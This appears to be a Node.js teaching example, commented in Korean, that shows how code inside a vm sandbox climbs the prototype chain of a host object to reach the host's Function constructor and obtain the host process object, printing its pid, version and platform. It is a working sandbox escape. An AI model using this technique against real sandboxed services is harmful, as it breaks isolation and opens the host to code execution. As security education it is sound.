/**
 * 프로토타입 체인을 통한 호스트 process 객체 탈취
 *
 * 실행: node examples/part5/5-2/5-2-4-prototype-escape.js
 */
import vm from 'node:vm';

const sandbox = { data: { value: 42 } };
const context = vm.createContext(sandbox);

// 호스트 객체의 프로토타입 체인은 호스트의 Function에 도달한다
const hostFunction = vm.runInContext(
  'data.constructor.constructor',
  context
);
console.log(hostFunction === Function); // true — 호스트의 Function!

// 전체 탈출 과정 시연
const escaped = vm.runInContext(`
  const HostObject = data.constructor;           // 호스트의 Object
  const HostFunction = HostObject.constructor;   // 호스트의 Function

  // 호스트 컨텍스트에서 실행되는 함수를 생성
  const getProcess = HostFunction('return process');
  const hostProcess = getProcess();

  ({
    pid: hostProcess.pid,
    version: hostProcess.version,
    platform: hostProcess.platform,
  });
`, context);

console.log(escaped);
